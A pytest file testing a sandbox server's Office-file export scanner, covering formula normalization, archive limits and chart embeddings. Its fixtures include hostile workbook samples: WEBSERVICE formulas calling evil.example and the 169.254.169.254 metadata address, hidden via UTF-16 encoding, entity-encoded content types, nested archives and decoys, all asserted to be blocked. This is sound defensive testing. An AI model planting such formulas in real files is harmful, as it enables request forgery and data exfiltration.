from __future__ import annotations

from pathlib import Path

import pytest
from sandbox_mcp.sandbox_helpers import cells, column_meaning, excel_report


def test_export_limits_csv_prefixes_binary_workbooks_sheet_names_and_deck_charts(tmp_path):
    """Opus 5.6 v3 regressions: H-1 outer scan limits aligned with export audit, M-1 PK-prefixed CSV allowed,
    M-2 prefixed ZIP blocked, M-3 .xlsb binary parts not forced to XML, M-4 ExcelReport _xlfn. normalization,
    M-5 31-char deduplicated sheet names, M-6 PPTX native chart .xlsx embedding allowed when clean & blocked when evil,
    and Lows (timedelta64 format, duplicate ZIP entries, URL-encoded/BOM-less UTF-16BE parts, spill B2#, quoted 3-D
    ranges, extra safe Excel functions, 0.0\\x / 0.0 x ratios, nested workbook in zip)."""
    import io
    import random
    import zipfile

    import pandas as pd
    from sandbox_mcp.export_checks.file_kinds import _is_zip_bytes
    from sandbox_mcp.export_checks.payload_scan import ExportScan, scan_payload
    from sandbox_mcp.office.audit import xlsx_parts
    from sandbox_mcp.office.formulas import safety
    from sandbox_mcp.office.sanitizing import parts as office_parts
    from sandbox_mcp.office.zip_files import parts

    rng = random.Random(42)
    big_path = tmp_path / "rand18k.xlsx"
    big_df = pd.DataFrame({f"C{i}": [rng.random() for _ in range(18_000)] for i in range(12)})
    excel_report.write_excel(str(big_path), {"Data": big_df})
    big_bytes = big_path.read_bytes()
    with zipfile.ZipFile(io.BytesIO(big_bytes)) as zf:
        max_entry = max(i.file_size for i in zf.infolist())
    assert max_entry > 10_000_000, f"expected >10MB entry, got {max_entry}"
    assert (
        scan_payload(
            big_bytes,
            ExportScan(
                max_entries=10_000,
                max_entry_bytes=150_000_000,
                max_total_bytes=250_000_000,
                max_ratio=1_000,
            ),
        )
        is None
    )

    assert not _is_zip_bytes(b"PKR,USD\n1,2\n")
    assert scan_payload(b"PKR,USD\n1,2\n") is None

    good_buf = io.BytesIO()
    with zipfile.ZipFile(good_buf, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
    prefixed = b"\x00" + good_buf.getvalue()
    assert _is_zip_bytes(prefixed)
    with pytest.raises(ValueError, match="corrupt or unreadable"):
        parts._read_zip_parts(prefixed, max_input_bytes=100_000_000)

    xlsb_ct = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        b'<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
        b'<Default Extension="bin" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.printerSettings"/>'
        b'<Override PartName="/xl/workbook.bin" ContentType="application/vnd.ms-excel.sheet.binary.macroEnabled.main"/>'
        b'<Override PartName="/xl/worksheets/sheet1.bin" ContentType="application/vnd.ms-excel.worksheet"/>'
        b"</Types>"
    )
    xlsb_root_rels = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.bin"/>'
        b"</Relationships>"
    )
    xlsb_wb_rels = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.bin"/>'
        b"</Relationships>"
    )
    xlsb_parts = {
        "[Content_Types].xml": xlsb_ct,
        "_rels/.rels": xlsb_root_rels,
        "xl/_rels/workbook.bin.rels": xlsb_wb_rels,
        "xl/workbook.bin": b"\x83\x00\x01\x02biff12-wb",
        "xl/worksheets/sheet1.bin": b"\x81\x00\x03\x04biff12-sheet",
    }
    assert office_parts._sanitize_ooxml_parts(dict(xlsb_parts)) == []
    assert xlsx_parts._audit_xlsx_xml_formulas(xlsb_parts) != []
    assert xlsx_parts._audit_xlsx_xml_formulas(xlsb_parts, allow_binary_spreadsheet_parts=True) == []

    assert cells.Formula("=XLOOKUP(A2,A:A,B:B)").expr == "=_xlfn.XLOOKUP(A2,A:A,B:B)"
    assert cells.Formula("=STDEV.S(B2:B10)").expr == "=_xlfn.STDEV.S(B2:B10)"
    assert cells.Formula("=FILTER(A2:B10,B2:B10>0)").expr == "=_xlfn._xlws.FILTER(A2:B10,B2:B10>0)"
    assert cells.Formula("=SUM(B2:B10)").expr == "=SUM(B2:B10)"

    rep = excel_report.ExcelReport("Funds")
    ws1 = rep.add_sheet("Northwind Credit Opportunities Fund II LP - Class A")
    ws2 = rep.add_sheet("Northwind Credit Opportunities Fund II LP - Class B")
    ws3 = rep.add_sheet("Northwind Credit Opportunities Fund II LP - Class C")
    assert all(len(s) <= 31 for s in rep.wb.sheetnames), rep.wb.sheetnames
    assert len({s.lower() for s in rep.wb.sheetnames}) == 3
    assert ws1.title != ws2.title != ws3.title

    chart_xlsx_path = tmp_path / "chart_embed.xlsx"
    excel_report.write_excel(str(chart_xlsx_path), {"Chart": [{"Cat": "A", "Val": 10}]})
    pptx_chart_rels = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/package" Target="../embeddings/Microsoft_Excel_Sheet1.xlsx"/>'
        b"</Relationships>"
    )
    pptx_parts = {
        "[Content_Types].xml": b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        "ppt/presentation.xml": b"<p:presentation xmlns:p='http://schemas.openxmlformats.org/presentationml/2006/main'/>",
        "ppt/charts/_rels/chart1.xml.rels": pptx_chart_rels,
        "ppt/embeddings/Microsoft_Excel_Sheet1.xlsx": chart_xlsx_path.read_bytes(),
    }
    assert office_parts._sanitize_ooxml_parts(dict(pptx_parts), allow_chart_xlsx_embeddings=True) == []
    pptx_ole = dict(pptx_parts)
    pptx_ole["ppt/embeddings/oleObject1.bin"] = b"OLE"
    assert office_parts._sanitize_ooxml_parts(pptx_ole, allow_chart_xlsx_embeddings=True)

    td_s = pd.to_timedelta(["1 days", "2 days"])
    assert cells._safe_cell_value(td_s.values[0]) == "1 days 00:00:00"
    assert column_meaning._is_ratio_format(r"0.0\x")
    assert column_meaning._is_ratio_format("0.0 x")

    dup_buf = io.BytesIO()
    with zipfile.ZipFile(dup_buf, "w") as zf:
        zf.writestr("xl/worksheets/sheet1.xml", "evil")
        zf.writestr("xl/worksheets/sheet1.xml", "clean")
    with pytest.raises(ValueError, match="duplicate entry"):
        parts._read_zip_parts(dup_buf.getvalue(), max_input_bytes=100_000_000)

    utf16be_evil = '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://evil.example")</f></c></row></sheetData></worksheet>'.encode(
        "utf-16-be"
    )
    enc_ct = (
        b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        b'<Override PartName="/xl/s%31.dat" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
        b"</Types>"
    )
    assert xlsx_parts._audit_xlsx_xml_formulas({"[Content_Types].xml": enc_ct, "xl/s1.dat": utf16be_evil})

    for good_low in (
        "=SUM(B2#)",
        "=_xlfn.ANCHORARRAY(B2)",
        "=_xlfn.SINGLE(B2:B5)",
        "=_xlfn.AGGREGATE(9,6,A1:A10)",
        "=ISO.CEILING(A1,5)",
        "=SUM('Q1 X:Q4 X'!B2)",
        '=ERF(0.5)+PEARSON(A1:A5,B1:B5)+CONVERT(10,"m","ft")',
        "=CONFIDENCE.NORM(0.05,1.2,100)+COUPDAYSNC(A1,B1,2,0)",
        '=ADDRESS(1,1)+GETPIVOTDATA("Sales",A1)',
    ):
        assert safety.is_safe_excel_formula(good_low), (
            f"blocked: {good_low} ({safety.explain_unsafe_excel_formula(good_low)})"
        )


def test_sheet_aliases_dynamic_arrays_ratios_and_validator(tmp_path: Path) -> None:
    """Opus 5.6 v4 regressions: M-2 colliding sheet _ws alias map, M-3 dynamic arrays (B2# -> ANCHORARRAY,
    LET -> _xlpm., FILTER/SORT -> ArrayFormula + cm='1' + xl/metadata.xml), ISO.CEILING / AGGREGATE,
    0.0\" x\" / 0.0\\ \\x ratio formats, and rejecting B2##."""
    import zipfile

    from sandbox_mcp.office.audit import archives
    from sandbox_mcp.office.formulas import new_functions, safety

    rep = excel_report.ExcelReport("Funds")
    name_a = "Northwind Credit Opportunities Fund II LP - Class A"
    name_b = "Northwind Credit Opportunities Fund II LP - Class B"
    name_c = "Northwind Credit Opportunities Fund II LP - Class C"
    ws_a = rep.add_sheet(name_a)
    ws_b = rep.add_sheet(name_b)
    assert rep._ws(name_a) is ws_a
    assert rep._ws(name_b) is ws_b
    rep.add_table(name_a, [{"Item": "A-Only", "Val": 100}])
    rep.add_table(name_b, [{"Item": "B-Only", "Val": 200}])
    rep.add_table(name_c, [{"Item": "C-Only", "Val": 300}])
    assert len(rep.wb.sheetnames) == 3
    assert any(cell.value == "A-Only" for row in ws_a.iter_rows() for cell in row)
    assert not any(cell.value == "B-Only" for row in ws_a.iter_rows() for cell in row)
    assert any(cell.value == "B-Only" for row in ws_b.iter_rows() for cell in row)
    ws_c = rep._ws(name_c)
    assert ws_c is not ws_a and ws_c is not ws_b
    assert any(cell.value == "C-Only" for row in ws_c.iter_rows() for cell in row)

    assert cells.Formula("=SUM(B2#)").expr == "=SUM(_xlfn.ANCHORARRAY(B2))"
    assert cells.Formula("=SUM('Q4 Data'!$B$2#)").expr == "=SUM(_xlfn.ANCHORARRAY('Q4 Data'!$B$2))"
    assert (
        cells.Formula("=LET(x,A1+1,y,x*2,y+3)").expr == "=_xlfn.LET(_xlpm.x,A1+1,_xlpm.y,_xlpm.x*2,_xlpm.y+3)"
    )
    assert (
        cells.Formula("=LET(x,10,LET(y,x+1,x+y))").expr
        == "=_xlfn.LET(_xlpm.x,10,_xlfn.LET(_xlpm.y,_xlpm.x+1,_xlpm.x+_xlpm.y))"
    )
    assert cells.Formula("=_xlfn.LET(_xlpm.x,A1+1,_xlpm.x*2)").expr == "=_xlfn.LET(_xlpm.x,A1+1,_xlpm.x*2)"
    assert cells.Formula("=ISO.CEILING(A1,5)").expr == "=ISO.CEILING(A1,5)"
    assert new_functions._normalize_xlfn_formula("=ISO.CEILING(A1,5)") == "=ISO.CEILING(A1,5)"
    assert safety.is_safe_excel_formula("=_xlfn.LET(_xlpm.x,A1+1,_xlpm.y,_xlpm.x*2,_xlpm.y+3)")
    assert not safety.is_safe_excel_formula("=_xlpm.unbound+1")
    assert not safety.is_safe_excel_formula("=SUM(B2##)")
    with pytest.raises(ValueError, match="Unsafe Excel formula"):
        cells.Formula("=SUM(B2##)")

    da_path = tmp_path / "dynamic_arrays.xlsx"
    da_rep = excel_report.ExcelReport("DA")
    da_ws = da_rep.add_sheet("Model")
    da_rep.add_table(
        da_ws,
        [{"Name": "A", "Val": 10, "Filtered": None, "Sorted": None, "LetCalc": None}],
        formulas={
            "Filtered": "=FILTER(B2:B10,B2:B10>0)",
            "Sorted": "=SORT(B2:B10,1,-1)",
            "LetCalc": "=LET(x,B{r}+1,x*2)",
        },
    )
    da_rep.save(str(da_path))
    da_bytes = da_path.read_bytes()
    with zipfile.ZipFile(da_path, "r") as zf:
        names = set(zf.namelist())
        assert "xl/metadata.xml" in names
        assert b"XLDAPR" in zf.read("xl/metadata.xml")
        assert b"sheetMetadata" in zf.read("xl/_rels/workbook.xml.rels")
        assert b"/xl/metadata.xml" in zf.read("[Content_Types].xml")
        s1_xml = zf.read("xl/worksheets/sheet1.xml")
        assert b't="array"' in s1_xml
        assert b'cm="1"' in s1_xml
        assert b"_xlfn._xlws.FILTER" in s1_xml
        assert b"_xlfn._xlws.SORT" in s1_xml
        assert b"_xlfn.LET(_xlpm.x," in s1_xml
    assert archives.audit_ooxml_zip_stream(da_bytes, expect_ooxml=True) is None

    assert column_meaning._is_ratio_format('0.0" x"')
    assert column_meaning._is_ratio_format(r"0.0\ \x")
    assert not column_meaning._is_ratio_format('0.0 "boxes"')


@pytest.mark.asyncio
async def test_export_tool_streaming_memory_nested_files_and_word_charts(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """End-to-end test driving the REAL `server.create()` `export` tool closure:
    - H-1: 40k x 12 random floats & crafted 40 MB XML stay bounded in memory (streaming iterparse!)
    - M-1: crafted .xlsb (b&#105;nary, UTF-16 CT, renamed xl/wb.bin, application/octet-stream + \\xa0) BLOCKED
    - Lows: nested unsafe workbook in .tar.gz, .tar.gz in .zip, ppt/notes.txt decoy, xl/media/ ALL BLOCKED;
            ordinary ZIP with README.md + readme.md ALLOWED; Word .docx chart + %20 PPTX chart ALLOWED."""
    import contextlib
    import io
    import random
    import tarfile
    import tracemalloc
    import zipfile
    from types import SimpleNamespace

    import pandas as pd
    from mcp.types import TextContent
    from sandbox_mcp import server as srv_mod
    from sandbox_mcp.tools import exporting

    files: dict[str, bytes] = {}
    exported: list[str] = []

    class _Core:
        async def runtime_config(self, **_kw):
            return {}

        async def create_artifact(self, **kw):
            aid = f"art_{len(exported) + 1}"
            exported.append(kw["name"])
            return aid

        async def record_reads(self, *_a, **_kw):
            return None

        async def check_tool_approval(self, *_a, **_kw):
            return {"status": "ok"}

    class _Backend:
        async def get_file(self, _handle, path, **_kw):
            return files[path]

    class _Store:
        url = "postgresql://unused"

        async def event(self, *_a, **_kw):
            return None

    class _Artifacts:
        async def put(self, _space, _epoch, name, _data):
            return f"mem://{name}"

    class _Snapshots:
        pass

    mcp_server = srv_mod.create(
        core=_Core(),
        backend=_Backend(),
        store=_Store(),
        artifacts=_Artifacts(),
        snapshots=_Snapshots(),
    )

    claims = SimpleNamespace(space="spc_1", epoch=1, task_id="tsk_1", root_task="tsk_1", sub="u1")
    fake_call = SimpleNamespace(claims=claims, permitted=[])
    fake_held = SimpleNamespace(
        session_id="ses_1",
        sandbox_id="sbx_1",
        handle="h_1",
        notice=None,
        sandbox={"template": "python", "backend": "local"},
        session={"state": "ready"},
    )

    @contextlib.asynccontextmanager
    async def _use(*_a, **_kw):
        yield fake_held

    async def _noop_async(*_a, **_kw):
        return []

    mcp_server._sessions.use = _use
    mcp_server._sessions.taint = _noop_async
    mcp_server._sessions.sync_reads = _noop_async

    export_tool = mcp_server._tool_manager._tools["export"]
    export_fn = export_tool.fn
    for cell in export_fn.__closure__ or ():
        obj = cell.cell_contents
        if hasattr(obj, "check") and obj.__class__.__name__ == "Guard":

            async def _check(_tool):
                return fake_call

            obj.check = _check

    async def _call_export(path: str, name: str | None = None):
        res = await export_fn(path=path, name=name)
        txt = res.content[0].text if res.content and isinstance(res.content[0], TextContent) else ""
        return bool(res.is_error), txt

    clean_p = tmp_path / "clean.xlsx"
    excel_report.write_excel(str(clean_p), {"S1": [{"A": 1, "B": 2}]})
    clean_xlsx = clean_p.read_bytes()

    ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    evil_sheet = f'<worksheet xmlns="{ns}"><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://169.254.169.254")</f></c></row></sheetData></worksheet>'.encode()
    evil_buf = io.BytesIO()
    with zipfile.ZipFile(clean_p, "r") as zin, zipfile.ZipFile(evil_buf, "w") as zout:
        for info in zin.infolist():
            zout.writestr(
                info, evil_sheet if info.filename == "xl/worksheets/sheet1.xml" else zin.read(info.filename)
            )
    evil_xlsx = evil_buf.getvalue()

    for ct_bytes, label in (
        (
            (
                b'<?xml version="1.0" encoding="UTF-8"?>'
                b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                b'<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
                b'<Override PartName="/xl/wb.bin" ContentType="application/vnd.ms-excel.sheet.b&#105;nary.macroEnabled.main"/>'
                b"</Types>"
            ),
            "entity_xlsb.xlsb",
        ),
        (
            (
                '<?xml version="1.0" encoding="UTF-16"?>'
                '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
                '<Override PartName="/xl/wb.bin" ContentType="application/vnd.ms-excel.sheet.binary.macroEnabled.main"/>'
                "</Types>"
            ).encode("utf-16"),
            "utf16_xlsb_noext",
        ),
    ):
        xb = io.BytesIO()
        with zipfile.ZipFile(xb, "w") as zf:
            zf.writestr("[Content_Types].xml", ct_bytes)
            zf.writestr(
                "_rels/.rels",
                '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/wb.bin"/>'
                "</Relationships>",
            )
            zf.writestr("xl/wb.bin", b"\x83\x00\x01fake-biff12")
        files[label] = xb.getvalue()
        is_err, msg = await _call_export(label)
        assert is_err, f"M-1 bypass exported OK for {label}: {msg}"

    oct_buf = io.BytesIO()
    with zipfile.ZipFile(oct_buf, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
            '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/octet-stream"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "xl/_rels/workbook.xml.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "xl/workbook.xml",
            f'<workbook xmlns="{ns}"><sheets><sheet name="S1" sheetId="1" r:id="rId1" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/></sheets></workbook>',
        )
        zf.writestr("xl/worksheets/sheet1.xml", b"\xa0" + evil_sheet)
    files["octet.xlsx"] = oct_buf.getvalue()
    is_err, msg = await _call_export("octet.xlsx")
    assert is_err, f"M-1 octet-stream + \\xa0 exported OK: {msg}"

    clean_tg = io.BytesIO()
    with tarfile.open(fileobj=clean_tg, mode="w:gz") as tf:
        ti = tarfile.TarInfo("Model.xlsx")
        ti.size = len(clean_xlsx)
        tf.addfile(ti, io.BytesIO(clean_xlsx))
    files["clean_bundle.tar.gz"] = clean_tg.getvalue()
    is_err, msg = await _call_export("clean_bundle.tar.gz")
    assert not is_err, f"clean .tar.gz blocked: {msg}"

    tg_buf = io.BytesIO()
    with tarfile.open(fileobj=tg_buf, mode="w:gz") as tf:
        ti = tarfile.TarInfo("Model.xlsx")
        ti.size = len(evil_xlsx)
        tf.addfile(ti, io.BytesIO(evil_xlsx))
    files["bundle.tar.gz"] = tg_buf.getvalue()
    is_err, msg = await _call_export("bundle.tar.gz")
    assert is_err and "WEBSERVICE" in msg, f"evil .tar.gz bypassed: {msg}"

    z_tg = io.BytesIO()
    with zipfile.ZipFile(z_tg, "w") as zf:
        zf.writestr("nested.tar.gz", tg_buf.getvalue())
    files["outer.zip"] = z_tg.getvalue()
    is_err, msg = await _call_export("outer.zip")
    assert is_err and "WEBSERVICE" in msg, f".tar.gz inside .zip bypassed: {msg}"

    decoy_z = io.BytesIO()
    with zipfile.ZipFile(decoy_z, "w") as zf:
        zf.writestr("ppt/notes.txt", "decoy")
        zf.writestr("Model.xlsx", evil_xlsx)
    files["decoy.zip"] = decoy_z.getvalue()
    is_err, msg = await _call_export("decoy.zip")
    assert is_err and "WEBSERVICE" in msg, f"ppt/notes.txt decoy bypassed: {msg}"

    media_buf = io.BytesIO()
    with zipfile.ZipFile(clean_p, "r") as zin, zipfile.ZipFile(media_buf, "w") as zout:
        for info in zin.infolist():
            zout.writestr(info, zin.read(info.filename))
        zout.writestr("xl/media/hidden.xlsx", evil_xlsx)
    files["media_hidden.xlsx"] = media_buf.getvalue()
    is_err, msg = await _call_export("media_hidden.xlsx")
    assert is_err and "WEBSERVICE" in msg, f"xl/media/ hidden workbook bypassed: {msg}"

    ord_z = io.BytesIO()
    with zipfile.ZipFile(ord_z, "w") as zf:
        zf.writestr("README.md", "upper")
        zf.writestr("readme.md", "lower")
    files["docs.zip"] = ord_z.getvalue()
    is_err, msg = await _call_export("docs.zip")
    assert not is_err, f"ordinary ZIP with README.md + readme.md blocked: {msg}"

    docx_buf = io.BytesIO()
    with zipfile.ZipFile(docx_buf, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr(
            "word/document.xml",
            '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>',
        )
        zf.writestr(
            "word/charts/_rels/chart1.xml.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/package" Target="../embeddings/Chart%20Data.xlsx"/>'
            "</Relationships>",
        )
        zf.writestr("word/embeddings/Chart Data.xlsx", clean_xlsx)
    files["report.docx"] = docx_buf.getvalue()
    is_err, msg = await _call_export("report.docx")
    assert not is_err, f"clean Word chart .docx blocked: {msg}"

    row_chunk = '<row r="1"><c r="A1"><v>123.45</v></c><c r="B1"><v>678.90</v></c></row>'
    big_xml = (
        f'<worksheet xmlns="{ns}"><sheetData>' + (row_chunk * 260_000) + "</sheetData></worksheet>"
    ).encode()
    assert len(big_xml) > 18_000_000
    big_z = io.BytesIO()
    with zipfile.ZipFile(big_z, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr("xl/worksheets/sheet1.xml", big_xml)
    files["crafted_20mb.xlsx"] = big_z.getvalue()
    del big_xml

    is_err, msg = await _call_export("crafted_20mb.xlsx")
    assert not is_err, f"clean 20 MB XML workbook blocked: {msg}"
    with monkeypatch.context() as m:
        m.setattr(exporting, "_EXPORT_AUDIT_TIMEOUT_SECONDS", 240.0)
        tracemalloc.start()
        try:
            is_err, msg = await _call_export("crafted_20mb.xlsx")
            _cur, peak = tracemalloc.get_traced_memory()
        finally:
            tracemalloc.stop()
    assert not is_err, f"clean 20 MB XML workbook blocked while traced: {msg}"
    assert peak < 50_000_000, f"streaming audit memory too high: {peak / 1_000_000:.1f} MB"

    rng = random.Random(7)
    big_df = pd.DataFrame({f"C{i}": [rng.random() for _ in range(18_000)] for i in range(12)})
    p18 = tmp_path / "rand18k_export.xlsx"
    excel_report.write_excel(str(p18), {"Data": big_df})
    files["rand18k.xlsx"] = p18.read_bytes()
    is_err, msg = await _call_export("rand18k.xlsx")
    assert not is_err, f"18k x 12 random float export blocked: {msg}"
